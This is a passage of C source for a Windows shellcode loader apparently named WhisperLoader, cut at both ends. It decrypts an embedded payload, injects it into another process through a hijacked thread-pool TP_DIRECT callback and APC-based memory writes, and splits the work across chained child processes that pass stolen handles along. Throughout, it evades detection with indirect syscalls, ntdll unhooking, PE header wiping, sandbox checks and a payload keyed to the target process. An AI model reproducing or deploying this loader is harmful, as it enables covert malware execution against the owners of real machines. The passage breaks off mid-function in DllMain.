        if (ReadRemoteQword(g_tpInjectTarget.hProcess, g_tpInjectTarget.pTpDirectCallbackVA, &ullCallback) &&
            ullCallback == (ULONGLONG)((ULONG_PTR)pAllocatedAddress + WL_STUB_ENTRY_OFFSET))
        {
            bPatched = TRUE;
            break;
        }

        (VOID)WlDelayMs(25, 25);
    }

    if (!bPatched)
    {
        // A queued user APC cannot be taken back: the region stays, or the patch would land in freed memory, and
        // the restore APC behind it disarms the hijack again once the thread delivers both
        *pbKeepRegion = TRUE;
        QueueRestoreCallbackApc(pAllocatedAddress);
        DBG("[!] The Patch APC Was Not Delivered Within %ums - Nothing Fired, A Restore APC Is Queued Behind It, The Region Stays", TNC_WAIT_TIMEOUT_MS);
        return FALSE;
    }

    *pbKeepRegion = TRUE;                                   // from here on the target dispatches through the region

    DBG("[+] TP_DIRECT.Callback Verified: 0x%p (Restore Stub Entry)", (PVOID)(ULONG_PTR)ullCallback);

    //
    // (4) Fire one completion packet with KeyContext pointing at the
    //     TP_DIRECT. TppWorkerThread's dispatch reads [KeyContext + 0x38]
    //     (now the shellcode-entry pointer) and calls it with RCX = KeyContext.
    //
    INITIALIZE_SYSCALL(g_Syscalls.ntSetIoCompletion);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(g_tpInjectTarget.hIoCompletion,
        g_tpInjectTarget.pTpDirectVA,                                           // KeyContext = &TP_DIRECT
        NULL,                                                                   // ApcContext
        (ULONG_PTR)STATUS_SUCCESS,                                              // IoStatus
        (ULONG_PTR)0x00                                                         // IoStatusInformation
    );
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] NtSetIoCompletion Failed With Error: 0x%.8X - Putting The Original Callback Back", (UINT)(ntStatus));

        QueueRestoreCallbackApc(pAllocatedAddress);
        return FALSE;
    }

    DBG("[*] Completion Packet Fired (hIoCompletion=0x%p, KeyContext=&TP_DIRECT=0x%p)",
        g_tpInjectTarget.hIoCompletion, g_tpInjectTarget.pTpDirectVA);

    return TRUE;
}

#pragma endregion // TP_DIRECT.Callback Hijack

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// Child hand-off
//
// The Writer and Flipper are new instances of this image. Everything they need travels as ONE
// AES-256-CBC encrypted, hex-encoded message on the command line (key = SHA256(unmasked secret || "WLMSG"),
// fresh nonce per spawn), so no target PID, handle or pointer ever appears in a process command line.
// The three target handles travel through PS_ATTRIBUTE_HANDLE_LIST instead.

typedef struct _WL_CHILD_MSG
{
    ULONGLONG        uNonce;              // fresh random per spawn: varies the ciphertext every run
    UINT32           uRole;               // WL_ROLE_WRITER | WL_ROLE_FLIPPER
    UINT32           uReserved;           // 0
    TP_INJECT_TARGET Target;
    PVOID            pAllocatedAddress;   // Flipper only, else NULL
    SIZE_T           cbSize;              // Flipper only, else 0
    UINT32           uChecksum;           // WlCrc32b over bytes [offsetof(WL_CHILD_MSG, uRole) .. offsetof(WL_CHILD_MSG, uChecksum))
    UINT32           uPad;                // 0
} WL_CHILD_MSG;

#define WL_CHILD_MSG_ENC_LEN  ((sizeof(WL_CHILD_MSG) + 15) & ~(SIZE_T)15)

typedef struct _WL_SELF_PATHS
{
    WCHAR           wszImageNt[MAX_PATH + 4];         // NtCreateUserProcess image path: "\??\<win32 path>"
    WCHAR           wszImageWin32[MAX_PATH];          // Win32 path of the child image
    WCHAR           wszArgPrefix[2 * MAX_PATH + 32];  // everything the command line carries before the hex blob
} WL_SELF_PATHS;

//
// The child-message key never touches the command line: SHA256(secret || UTF16LE("WLMSG"))
//
static VOID WlDeriveMsgKey(OUT BYTE k[32])
{
    BYTE    s[32];

    WlUnmask(s, g_WlSecret, g_WlMask);
    WlSha256(k, s, sizeof(s), (const BYTE*)L"WLMSG", 10);
    WlSecureZero(s, sizeof(s));
}

//
// Image path, NT path and argument prefix of the loader itself:
//   EXE : image = the running EXE;          prefix = "\"<exe>\""
//   DLL : image = <System32>\rundll32.exe;  prefix = "\"<rundll32>\" \"<dll>\"," WL_EXPORT_FIRST_STR
//         (a DLL is not a process image: the children run as rundll32.exe "<dll>,<export>" <hex blob>)
//
static BOOL WlGetSelfPaths(OUT WL_SELF_PATHS* p)
{
    PWSTR   pCursor     = NULL;
    SIZE_T  cchLeft     = 0;

    memset(p, 0, sizeof(*p));

#if !WL_IS_DLL
    WCHAR   wzSelf[MAX_PATH]  = { 0 };

    if (!GetModuleInfoFromHandle(NULL, NULL, wzSelf))
    {
        DBG("[!] GetModuleInfoFromHandle Failed");
        return FALSE;
    }

    memcpy(p->wszImageWin32, wzSelf, (wcslen(wzSelf) + 1) * sizeof(WCHAR));
#else
    WCHAR   wzNtdll[MAX_PATH]      = { 0 };
    WCHAR   wzSelf[MAX_PATH]       = { 0 };
    WCHAR   wzSelfDos[MAX_PATH]    = { 0 };
    PWSTR   pwszSlash              = NULL;

    if (!GetModuleInfoFromHandle(GetModuleHandleH(WLH_NTDLLDLL), NULL, wzNtdll) ||
        !GetModuleInfoFromHandle(g_hSelf, NULL, wzSelf))
    {
        DBG("[!] GetModuleInfoFromHandle Failed");
        return FALSE;
    }

    // rundll32.exe lives next to ntdll (System32, never the SysWOW64 redirect)
    if (!WlNtPathToDosPath(wzNtdll, p->wszImageWin32, MAX_PATH))
        return FALSE;

    pwszSlash = wcsrchr(p->wszImageWin32, L'\\');
    if (!pwszSlash || (SIZE_T)(pwszSlash - p->wszImageWin32) + 1 + ARRAYSIZE(L"rundll32.exe") > MAX_PATH)
        return FALSE;

    memcpy(pwszSlash + 1, L"rundll32.exe", ARRAYSIZE(L"rundll32.exe") * sizeof(WCHAR));

    if (!WlNtPathToDosPath(wzSelf, wzSelfDos, MAX_PATH))
        return FALSE;
#endif

    // NT image path: "\??\" + Win32 path
    pCursor = p->wszImageNt;
    cchLeft = ARRAYSIZE(p->wszImageNt);
    if (!WlCatW(&pCursor, &cchLeft, L"\\??\\") || !WlCatW(&pCursor, &cchLeft, p->wszImageWin32))
        return FALSE;

    // Argument prefix: the image, quoted, plus (DLL form) the "dll,export" rundll32 drives
    pCursor = p->wszArgPrefix;
    cchLeft = ARRAYSIZE(p->wszArgPrefix);
    if (!WlCatW(&pCursor, &cchLeft, L"\"") || !WlCatW(&pCursor, &cchLeft, p->wszImageWin32))
        return FALSE;

#if !WL_IS_DLL
    if (!WlCatW(&pCursor, &cchLeft, L"\""))
        return FALSE;
#else
    if (!WlCatW(&pCursor, &cchLeft, L"\" \"") || !WlCatW(&pCursor, &cchLeft, wzSelfDos) ||
        !WlCatW(&pCursor, &cchLeft, L"\",") || !WlCatW(&pCursor, &cchLeft, WL_EXPORT_FIRST_STR))
        return FALSE;
#endif

    return TRUE;
}

//
// Spawn a child role: encrypt the WL_CHILD_MSG (target record + role-specific fields), hex-encode it on the
// child's command line and hand the three target handles down through the inherit list.
//
static BOOL WlSpawnChild(IN UINT32 uRole, IN OPTIONAL PVOID pAllocatedAddress, IN SIZE_T cbSize)
{
    WL_CHILD_MSG  Msg                         = { 0 };
    WL_SELF_PATHS sp                          = { 0 };
    UCHAR         buf[WL_CHILD_MSG_ENC_LEN]   = { 0 };
    BYTE          kMsg[32];
    WCHAR         wszCmd[ARRAYSIZE(sp.wszArgPrefix) + 2 * WL_CHILD_MSG_ENC_LEN + 1];
    PWSTR         pCursor                     = wszCmd;
    SIZE_T        cchLeft                     = ARRAYSIZE(wszCmd);
    HANDLE        hInheritList[3]             = { 0 };

    if (!WlGetSelfPaths(&sp))
    {
        DBG("[!] WlGetSelfPaths Failed");
        return FALSE;
    }

    Msg.uNonce             = ((ULONGLONG)WlRand32() << 32) | WlRand32();
    Msg.uRole              = uRole;
    Msg.Target             = g_tpInjectTarget;
    Msg.pAllocatedAddress  = pAllocatedAddress;
    Msg.cbSize             = cbSize;
    Msg.uChecksum          = WlCrc32b((const UCHAR*)&Msg + offsetof(WL_CHILD_MSG, uRole),
                                      offsetof(WL_CHILD_MSG, uChecksum) - offsetof(WL_CHILD_MSG, uRole));

    memcpy(buf, &Msg, sizeof(Msg));
    WlSecureZero(&Msg, sizeof(Msg));

    WlDeriveMsgKey(kMsg);
    (VOID)WlAes256CbcEncrypt(buf, buf, WL_CHILD_MSG_ENC_LEN, kMsg, g_WlMsgIv);
    WlSecureZero(kMsg, sizeof(kMsg));

    if (!WlCatW(&pCursor, &cchLeft, sp.wszArgPrefix))
        return FALSE;

    if (cchLeft < 2 * WL_CHILD_MSG_ENC_LEN + 2)
        return FALSE;

    *pCursor++ = L' ';
    WlHexEncode((uint16_t*)pCursor, buf, WL_CHILD_MSG_ENC_LEN);
    pCursor[2 * WL_CHILD_MSG_ENC_LEN] = L'\0';
    WlSecureZero(buf, sizeof(buf));

    hInheritList[0] = g_tpInjectTarget.hProcess;
    hInheritList[1] = g_tpInjectTarget.hThread;
    hInheritList[2] = g_tpInjectTarget.hIoCompletion;

    return SpawnChildProcess(sp.wszImageNt, wszCmd, SPAWN_HARDENED_CHILDREN, hInheritList, 3);
}

//
// Child side: decrypt the message in place, wipe the buffer, verify the CRC over everything after the nonce
// (the checksum field itself excluded) and the role value.
//
static BOOL WlChildParseBuf(IN OUT UCHAR buf[WL_CHILD_MSG_ENC_LEN], OUT WL_CHILD_MSG* pMsg)
{
    BYTE    kMsg[32];

    WlDeriveMsgKey(kMsg);
    (VOID)WlAes256CbcDecrypt(buf, buf, WL_CHILD_MSG_ENC_LEN, kMsg, g_WlMsgIv);
    WlSecureZero(kMsg, sizeof(kMsg));

    memcpy(pMsg, buf, sizeof(*pMsg));
    WlSecureZero(buf, WL_CHILD_MSG_ENC_LEN);

    return (pMsg->uChecksum == WlCrc32b((const UCHAR*)pMsg + offsetof(WL_CHILD_MSG, uRole),
                                        offsetof(WL_CHILD_MSG, uChecksum) - offsetof(WL_CHILD_MSG, uRole)) &&
            (pMsg->uRole == WL_ROLE_WRITER || pMsg->uRole == WL_ROLE_FLIPPER)) ? TRUE : FALSE;
}

//
// EXE form: argv[1] is the UTF-16 hex blob
//
static BOOL WlChildParseW(IN const WCHAR* pwszArg, OUT WL_CHILD_MSG* pMsg)
{
    SIZE_T  cch = wcslen(pwszArg);
    UCHAR   buf[WL_CHILD_MSG_ENC_LEN] = { 0 };

    if (cch != 2 * WL_CHILD_MSG_ENC_LEN)
        return FALSE;

    if (WlHexDecode(buf, sizeof(buf), (const uint16_t*)pwszArg, cch) < 0)
        return FALSE;

    return WlChildParseBuf(buf, pMsg);
}

#if WL_DEBUG
//
// Debug builds: log the exception that is about to end a role - code, faulting address and its offset inside
// this image (`x86_64-w64-mingw32-nm -n WhisperLoader.exe` names the function by that offset) - then let the
// process exit quietly, so a failure always leaves a trace in the log.
//
static LONG WINAPI WlCrashFilter(IN PEXCEPTION_POINTERS pException)
{
    PEXCEPTION_RECORD   pRecord = pException ? pException->ExceptionRecord : NULL;
    ULONG_PTR           uBase   = 0x00;

    if (!pRecord)
        return EXCEPTION_CONTINUE_SEARCH;

#if WL_IS_DLL
    uBase = (ULONG_PTR)g_hSelf;
#else
    uBase = (ULONG_PTR)GetModuleHandleH(0);
#endif

    DBG("[!] CRASH: code 0x%.8X at 0x%p (image base 0x%p, offset 0x%llX)",
        (UINT)pRecord->ExceptionCode, pRecord->ExceptionAddress, (PVOID)uBase, (ULONGLONG)((ULONG_PTR)pRecord->ExceptionAddress - uBase));

    if (pRecord->ExceptionCode == STATUS_ACCESS_VIOLATION && pRecord->NumberParameters >= 2)
        DBG("[!] CRASH: %s address 0x%p",
            pRecord->ExceptionInformation[0] ? "write to" : "read from", (PVOID)pRecord->ExceptionInformation[1]);

    return EXCEPTION_EXECUTE_HANDLER;
}
#endif

//
// Shared by every role: gadget scan, hashed import + indirect syscall resolution, AES tables, header wipe.
//
static BOOL WlInitialize(VOID)
{
#if WL_DEBUG
    SetUnhandledExceptionFilter(WlCrashFilter);
#endif

    HMODULE     hNtdll  = GetModuleHandleH(WLH_NTDLLDLL);

    if (!hNtdll)
    {
        DBG("[!] GetModuleHandleH Failed To Resolve NTDLL");
        return FALSE;
    }

    if (!InitializeUnguardGadget(hNtdll))
    {
        DBG("[!] InitializeUnguardGadget Failed");
        return FALSE;
    }

#if WL_UNHOOK_NTDLL
    // Fresh-copy unhook before any resolution: every stub read below is clean from here on
    if (!WlFreshText(hNtdll))
    {
        DBG("[!] WlFreshText Failed");
        return FALSE;
    }
#endif

    if (!InitializeFunctionsGlobal())
        return FALSE;

#if WL_IS_DLL
    // A DLL is not the process image: our own base is the allocation base of our data
    {
        MEMORY_BASIC_INFORMATION    Mbi         = { 0 };
        SIZE_T                      cbReturn    = 0;
        NTSTATUS                    ntStatus;

        INITIALIZE_SYSCALL(g_Syscalls.ntQueryVirtualMemory);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), (PVOID)&g_hSelf, (ULONG_PTR)MemoryBasicInformation, &Mbi, (ULONG_PTR)sizeof(Mbi), &cbReturn);
        if (!NT_SUCCESS(ntStatus) || !Mbi.AllocationBase)
        {
            DBG("[!] Self Base Query Failed With Error: 0x%.8X", (UINT)(ntStatus));
            return FALSE;
        }

        g_hSelf = (HMODULE)Mbi.AllocationBase;
    }
#endif

    WlAesInit();

#if WL_WIPE_HEADERS
    // Nothing below reads our own PE headers (the PEB loader block still hands out the base and the paths),
    // so zero the first page: a memory dump no longer shows a mapped image here.
    {
#if WL_IS_DLL
        PVOID   pBase   = (PVOID)g_hSelf;
#else
        PVOID   pBase   = (PVOID)GetModuleHandleH(0);
#endif
        SIZE_T  cb      = 0x1000;
        ULONG   uOld    = 0;
        NTSTATUS ntStatus;

        if (pBase)
        {
            INITIALIZE_SYSCALL(g_Syscalls.ntProtectVirtualMemory);
            ntStatus = (NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), &pBase, &cb, PAGE_READWRITE, &uOld);
            if (NT_SUCCESS(ntStatus))
            {
                memset(pBase, 0, 0x1000);

                INITIALIZE_SYSCALL(g_Syscalls.ntProtectVirtualMemory);
                (VOID)INVOKE_SYSCALL(NtCurrentProcess(), &pBase, &cb, PAGE_READONLY, &uOld);
            }
            else
            {
                DBG("[!] Header Wipe: NtProtectVirtualMemory Failed With Error: 0x%.8X", (UINT)(ntStatus));
            }
        }
    }
#endif

    return TRUE;
}

#pragma region Role Entry Points	

//
// Grandparent runs all target discovery (process scan, handle theft, pool walks) and hands the chosen
// target to the Writer through one encrypted child message on the Writer's command line, plus 3 inherited handles.
//
static int GrandparentMain(VOID)
{
    int     iExitCode                       = -1;

    if (!FindTpInjectTargetProcess())
    {
        DBG("[!] Grandparent: FindTpInjectTargetProcess Failed");
        goto _END_OF_FUNC;
    }

    DBG("[+] Grandparent: Target Process %ls (PID:%lu, TID:%lu)",
        g_tpInjectTarget.wszProcessName, g_tpInjectTarget.dwProcessId, g_tpInjectTarget.dwThreadId);
    DBG("[+] Grandparent: TP_DIRECT=0x%p &TP_DIRECT.Callback=0x%p OriginalCallback=0x%p",
        g_tpInjectTarget.pTpDirectVA, g_tpInjectTarget.pTpDirectCallbackVA, g_tpInjectTarget.pOriginalCallback);

    if (!WlSpawnChild(WL_ROLE_WRITER, NULL, 0))
    {
        DBG("[!] Grandparent: SpawnChildProcess Failed");
        goto _END_OF_FUNC;
    }

    DBG("[+] Grandparent: Spawned Writer Child Successfully");
    iExitCode = 0;

_END_OF_FUNC:
    // Target handles in g_tpInjectTarget were handed to Writer via the inherit
    // list on success. On failure, process exit reclaims them.
    return iExitCode;
}

//
// Writer restores g_tpInjectTarget from the child message (no scan), decrypts the payload, composes the
// wrapped buffer, allocates a fresh RW region in the target, writes it via TNC, and spawns the Flipper with
// the same inherited handles chained one level deeper.
//
// Wrapped buffer layout: [restore stub][payload][tail pad][8-byte Callback-patch value]
//
static int WriterChildMain(IN WL_CHILD_MSG* pMsg)
{
    PVOID       pAllocatedAddress               = NULL;
    PBYTE       pWrappedPayload                 = NULL;
    BYTE        key[32]                         = { 0 };
    BYTE        iv[16]                          = { 0 };
    ULONG       uWrappedSize                    = 0x00;
    ULONG_PTR   uShellcodeEntry                 = 0x00;
    BOOL        bKeepRegion                     = FALSE;
    int         iExitCode                       = -1;

    g_tpInjectTarget = pMsg->Target;

    DBG("[+] Writer: Inherited Target - PID:%lu TID:%lu hProcess=0x%p hThread=0x%p hIoCompletion=0x%p",
        g_tpInjectTarget.dwProcessId, g_tpInjectTarget.dwThreadId,
        g_tpInjectTarget.hProcess, g_tpInjectTarget.hThread, g_tpInjectTarget.hIoCompletion);
    DBG("[+] Writer: TP_DIRECT=0x%p &TP_DIRECT.Callback=0x%p OriginalCallback=0x%p",
        g_tpInjectTarget.pTpDirectVA, g_tpInjectTarget.pTpDirectCallbackVA, g_tpInjectTarget.pOriginalCallback);

    uWrappedSize = WL_STUB_SIZE + WL_PAYLOAD_LEN + WL_TAIL_PAD + sizeof(ULONG_PTR);

    if (!(pWrappedPayload = (PBYTE)WlAllocLocal(uWrappedSize)))
    {
        DBG("[!] WlAllocLocal Failed");
        goto _END_OF_FUNC;
    }

    // Emit the restore stub (seeds both data slots in one shot)
    EmitRestoreStub(pWrappedPayload, g_tpInjectTarget.pOriginalCallback, g_tpInjectTarget.pTpDirectCallbackVA);

    // Decrypt the payload straight into the wrapped buffer (--no-encrypt: copy the raw bytes instead). Full blocks
    // go in place; the last (padded) block goes through a scratch buffer so the random padding never spills past it.
#if WL_ENCRYPT
    WlUnmask(key, g_WlSecret, g_WlMask);
    memcpy(iv, g_WlIv, sizeof(iv));

#if WL_CONTEXT_KEYED
    // Context-keyed payload: the key only opens the payload inside the named target.
    // key = SHA256(secret || UTF16LE(UPPER(base image name)))
    {
        PWSTR   pwszName       = g_tpInjectTarget.wszProcessName;
        WCHAR   wzUp[MAX_PATH] = { 0 };
        SIZE_T  cchName        = wcslen(pwszName);

        if (cchName >= MAX_PATH) cchName = MAX_PATH - 1;
        for (SIZE_T i = 0; i < cchName; i++)
            wzUp[i] = (pwszName[i] >= L'a' && pwszName[i] <= L'z') ? (WCHAR)(pwszName[i] - 0x20) : pwszName[i];

        WlSha256(key, key, sizeof(key), (const BYTE*)wzUp, cchName * sizeof(WCHAR));
    }
#endif

    ULONG       cbFull = WL_PAYLOAD_LEN & ~(ULONG)15;
    WlAes256CbcDecrypt(pWrappedPayload + WL_STUB_SIZE, g_WlEncPayload, cbFull, key, iv);

    if (WL_PAYLOAD_LEN & 15)
    {
        UCHAR           tail[16]    = { 0 };
        const UCHAR*    pChain      = cbFull ? g_WlEncPayload + cbFull - sizeof(tail) : iv;

        WlAes256CbcDecrypt(tail, g_WlEncPayload + cbFull, sizeof(tail), key, pChain);
        memcpy(pWrappedPayload + WL_STUB_SIZE + cbFull, tail, WL_PAYLOAD_LEN & 15);
        WlSecureZero(tail, sizeof(tail));
    }
#else
    memcpy(pWrappedPayload + WL_STUB_SIZE, g_WlEncPayload, WL_PAYLOAD_LEN);
#endif

    WlSecureZero(key, sizeof(key));
    WlSecureZero(iv, sizeof(iv));

    // A context-keyed payload opened outside its target decrypts to garbage: refuse to inject it. The CRC-32
    // catches that and random damage; it is no MAC and stops nobody who edits the build itself.
    if (WlCrc32b(pWrappedPayload + WL_STUB_SIZE, WL_PAYLOAD_LEN) != WL_PAYLOAD_CRC)
    {
        DBG("[!] Payload Integrity Check Failed");
        goto _END_OF_FUNC;
    }

    DBG("[+] Writer: Wrapped Buffer Composed (%lu stub + %lu payload + %lu pad + %lu Callback-patch = %lu bytes)",
        (ULONG)WL_STUB_SIZE, (ULONG)WL_PAYLOAD_LEN, (ULONG)WL_TAIL_PAD, (ULONG)sizeof(ULONG_PTR), uWrappedSize);
    DBG("[+] Writer: Data Slots Seeded - value=0x%p (OriginalCallback), addr=0x%p (&TP_DIRECT.Callback)",
        g_tpInjectTarget.pOriginalCallback, g_tpInjectTarget.pTpDirectCallbackVA);

    if (!(pAllocatedAddress = AllocateVirtualMemory(g_tpInjectTarget.hProcess, uWrappedSize, PAGE_READWRITE)))
    {
        DBG("[!] AllocateVirtualMemory Failed");
        goto _END_OF_FUNC;
    }

    DBG("[+] Writer: Target Allocation At 0x%p (%lu bytes, RW)", pAllocatedAddress, uWrappedSize);

    uShellcodeEntry = (ULONG_PTR)pAllocatedAddress + WL_STUB_ENTRY_OFFSET;
    *(ULONG_PTR*)(pWrappedPayload + WL_STUB_SIZE + WL_PAYLOAD_LEN + WL_TAIL_PAD) = uShellcodeEntry;

    DBG("[+] Writer: Shellcode Entry 0x%p Planted At Tail (Offset %lu)",
        (PVOID)uShellcodeEntry, (ULONG)(WL_STUB_SIZE + WL_PAYLOAD_LEN + WL_TAIL_PAD));

    if (!WriteMemoryViaThreadNameApc(g_tpInjectTarget.hProcess, g_tpInjectTarget.hThread, pAllocatedAddress, pWrappedPayload, uWrappedSize, FALSE, &bKeepRegion))
    {
        DBG("[!] WriteMemoryViaThreadNameApc Failed");

        // A copy APC still queued in the target thread would write into freed memory: only a region with none
        // pending is taken back. Anything still in it is released with it.
        if (bKeepRegion)
            DBG("[!] Target Region 0x%p Left In Place: A Copy APC May Still Be Queued", pAllocatedAddress);
        else
        {
            FreeVirtualMemory(g_tpInjectTarget.hProcess, pAllocatedAddress, uWrappedSize);
            DBG("[+] Writer: Target Allocation Released");
        }
        goto _END_OF_FUNC;
    }

    // Inherited handles retain HANDLE_FLAG_INHERIT, so they chain down through another
    // PROCESS_CREATE_FLAGS_INHERIT_HANDLES + PS_ATTRIBUTE_HANDLE_LIST without re-duplication.
    if (!WlSpawnChild(WL_ROLE_FLIPPER, pAllocatedAddress, uWrappedSize))
    {
        DBG("[!] SpawnChildProcess Failed");
        FreeVirtualMemory(g_tpInjectTarget.hProcess, pAllocatedAddress, uWrappedSize);
        DBG("[+] Writer: Target Allocation Released");
        goto _END_OF_FUNC;
    }

    DBG("[+] Writer: Spawned Flipper Child Successfully");
    iExitCode = 0;

_END_OF_FUNC:
    if (pWrappedPayload)
    {
        WlFreeLocal(pWrappedPayload, uWrappedSize);          // wipes the decrypted payload
        pWrappedPayload = NULL;
    }
    // Target handles handed to Flipper via inherit list on success; process exit reclaims them on failure.
    return iExitCode;
}

//
// Flipper restores g_tpInjectTarget from the child message and invokes HijackTpDirectCallback.
// All syscalls on the target happen here.
//
static int FlipperChildMain(IN WL_CHILD_MSG* pMsg)
{
    PVOID   pAllocatedAddress   = NULL;
    SIZE_T  cbSize              = 0x00;
    BOOL    bKeepRegion         = FALSE;
    int     iExitCode           = -1;

    g_tpInjectTarget  = pMsg->Target;
    pAllocatedAddress = pMsg->pAllocatedAddress;
    cbSize            = pMsg->cbSize;

    DBG("[+] Flipper: Inherited Handles - hProcess=0x%p hThread=0x%p hIoCompletion=0x%p",
        g_tpInjectTarget.hProcess, g_tpInjectTarget.hThread, g_tpInjectTarget.hIoCompletion);
    DBG("[+] Flipper: Target Layout - pAllocatedAddress=0x%p cbSize=%lu TP_DIRECT=0x%p &TP_DIRECT.Callback=0x%p",
        pAllocatedAddress, (ULONG)cbSize, g_tpInjectTarget.pTpDirectVA, g_tpInjectTarget.pTpDirectCallbackVA);

#if WL_FLIP_DELAY_MS_MAX
    (VOID)WlDelayMs(WL_FLIP_DELAY_MS_MIN, WL_FLIP_DELAY_MS_MAX);
#endif
#if WL_SLEEP_BASE_MS
    (VOID)WlSleepJitter();                                 // --sleep-base: last pause before the flip
#endif

    if (!HijackTpDirectCallback(pAllocatedAddress, cbSize, &bKeepRegion))
    {
        DBG("[!] HijackTpDirectCallback Failed");

        if (!bKeepRegion)
        {
            FreeVirtualMemory(g_tpInjectTarget.hProcess, pAllocatedAddress, (ULONG)cbSize);
            DBG("[+] Flipper: Target Allocation Released");
        }
        goto _END_OF_FUNC;
    }

    DBG("[+] Flipper: Bye!");
    iExitCode = 0;

_END_OF_FUNC:
    return iExitCode;
}

#pragma endregion // Role Entry Points	

//
// Grandparent entry: the global rule (sleep, date window, OS build, sandbox/VM checks) runs once, here.
// A failed check exits silently with code 0.
//
static int RunWhisperPipeline(VOID)
{
#if WL_DEBUG
    // On a desktop this names the signed-in user's session and the OS build
    DBG("[i] Environment: session %lu, OS build %u", (ULONG)NtCurrentPeb()->SessionId, (UINT)NtCurrentPeb()->OSBuildNumber);
#endif

    if (!WlGlobalRule())
        return 0;

    return GrandparentMain();
}

static int WlDispatchChild(IN WL_CHILD_MSG* pMsg)
{
    if (pMsg->uRole == WL_ROLE_WRITER)
    {
        DBG("[+] Role: Writer");
        return WriterChildMain(pMsg);
    }

    if (pMsg->uRole == WL_ROLE_FLIPPER)
    {
        DBG("[+] Role: Flipper");
        return FlipperChildMain(pMsg);
    }

    DBG("[!] Unknown Role");
    return -1;
}

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// Entry points

#if !WL_IS_DLL

//
// EXE form:  no arguments            -> Grandparent
//            one hex blob argument  -> Writer / Flipper (child message)
//
int wmain(int argc, WCHAR* argv[])
{
    WL_CHILD_MSG  Msg   = { 0 };
    int           iExit = -1;

    if (!WlInitialize())
        goto _END_OF_FUNC;

    if (argc == 1)
    {
        DBG("[+] Role: Grandparent");
        iExit = RunWhisperPipeline();
    }
    else if (argc == 2 && WlChildParseW(argv[1], &Msg))
    {
        iExit = WlDispatchChild(&Msg);
    }
    else
    {
        DBG("[!] Invalid Invocation");
    }

_END_OF_FUNC:
    return iExit;
}

#else

static BOOL WlIsHexW(IN WCHAR w)
{
    return (w >= L'0' && w <= L'9') || (w >= L'a' && w <= L'f') || (w >= L'A' && w <= L'F') ? TRUE : FALSE;
}

//
// DLL form: every export of WL_EXPORT_LIST is `void NAME(void)`. rundll32.exe "<dll>,<name>" calls it, and so does
// any host through GetProcAddress. The role comes from the process command line (PEB, no Win32): a last argument
// made only of hex digits is the message of a child role, spawned as rundll32.exe "<dll>,<export>" <hex blob>.
// Any other last argument (the "<dll>,<export>" of a Grandparent's own command line, for one) means Grandparent.
// rundll32 exits when the export returns; the children it spawned are independent processes.
//
// 1 = child message parsed, 0 = no message (Grandparent), -1 = an all-hex argument that is not a valid message
//
static INT WlChildFromCommandLine(OUT WL_CHILD_MSG* pMsg)
{
    PUNICODE_STRING  pCmd     = &NtCurrentPeb()->ProcessParameters->CommandLine;
    PWSTR            pwszTail = NULL,
                     pwszBlob = NULL;
    WCHAR            wzBlob[2 * WL_CHILD_MSG_ENC_LEN + 1] = { 0 };
    SIZE_T           cch      = 0;

    if (!pCmd->Buffer || !pCmd->Length)
        return 0;

    pwszTail = (PWSTR)((PBYTE)pCmd->Buffer + pCmd->Length);        // one past the last character
    while (pwszTail > pCmd->Buffer && (pwszTail[-1] == L' ' || pwszTail[-1] == L'\t'))
        pwszTail--;

    pwszBlob = pwszTail;                                            // the last argument: back to the preceding blank
    while (pwszBlob > pCmd->Buffer && pwszBlob[-1] != L' ' && pwszBlob[-1] != L'\t')
        pwszBlob--;

    if (pwszBlob == pCmd->Buffer || pwszBlob == pwszTail)
        return 0;                                               // one single token, or nothing: no argument at all

    cch = (SIZE_T)(pwszTail - pwszBlob);
    for (SIZE_T i = 0; i < cch; i++)
    {
        if (!WlIsHexW(pwszBlob[i]))
            return 0;                                               // not a message: the Grandparent's own command line
    }

    if (cch != 2 * WL_CHILD_MSG_ENC_LEN)
        return -1;

    memcpy(wzBlob, pwszBlob, cch * sizeof(WCHAR));                 // WlChildParseW wants a NUL-terminated string
    return WlChildParseW(wzBlob, pMsg) ? 1 : -1;
}

static VOID WlExportMain(VOID)
{
    WL_CHILD_MSG  Msg   = { 0 };
    INT           iRole = 0;

    if (!WlInitialize())
        return;

    iRole = WlChildFromCommandLine(&Msg);
    if (iRole > 0)
    {
        (VOID)WlDispatchChild(&Msg);
    }
    else if (iRole < 0)
    {
        DBG("[!] Invalid Invocation");
    }
    else
    {
        DBG("[+] Role: Grandparent");
        (VOID)RunWhisperPipeline();
    }
}

//
// Every user-named export (WL_EXPORT_LIST in Generated.h) enters the same pipeline.
//
#define WL_EXPORT_ENTRY(name)                                                                                       \
    __declspec(dllexport) VOID name(VOID)                                                                            \
    {                                                                                                                \
        WlExportMain();                                                                                              \
    }

WL_EXPORT_LIST(WL_EXPORT_ENTRY)
#undef WL_EXPORT_ENTRY

#if WL_AUTOSTART
//
// --autostart: DllMain only creates the thread and returns; the body runs once the loader lock is released.
// rundll32.exe drives an export instead, so nothing starts twice.
//
static DWORD WINAPI WlGrandparentThread(LPVOID p)
{
    (void)p;
    return (DWORD)(WlInitialize() ? RunWhisperPipeline() : -1);
}

BOOL WINAPI DllMain(HINSTANCE hInst, DWORD dwReason, LPVOID lpReserved)
{
    NT_SYSCALL scThread = { 0 };
    NT_SYSCALL scClose  = { 0 };
    HANDLE     hThread  = NULL;
    WCHAR      wzHost[MAX_PATH] = { 0 };
    NTSTATUS   ntStatus;

    (void)hInst;
    (void)lpReserved;
    if (dwReason != DLL_PROCESS_ATTACH)
        return TRUE;

    if (GetModuleInfoFromHandle(NULL, wzHost, NULL) && HashIStringW(WlBaseNameW(wzHost)) == WL_RUNDLL32_HASH)
        return TRUE;

    if (!InitializeIndirectSyscall(WLH_NTCREATETHREADEX, &scThread) || !InitializeIndirectSyscall(WLH_NTCLOSE, &scClose))
        return TRUE;

    INITIALIZE_SYSCALL(scThread);
    // ZeroBits, StackSize and MaximumStackSize are SIZE_T and travel on the stack: the casts keep their whole
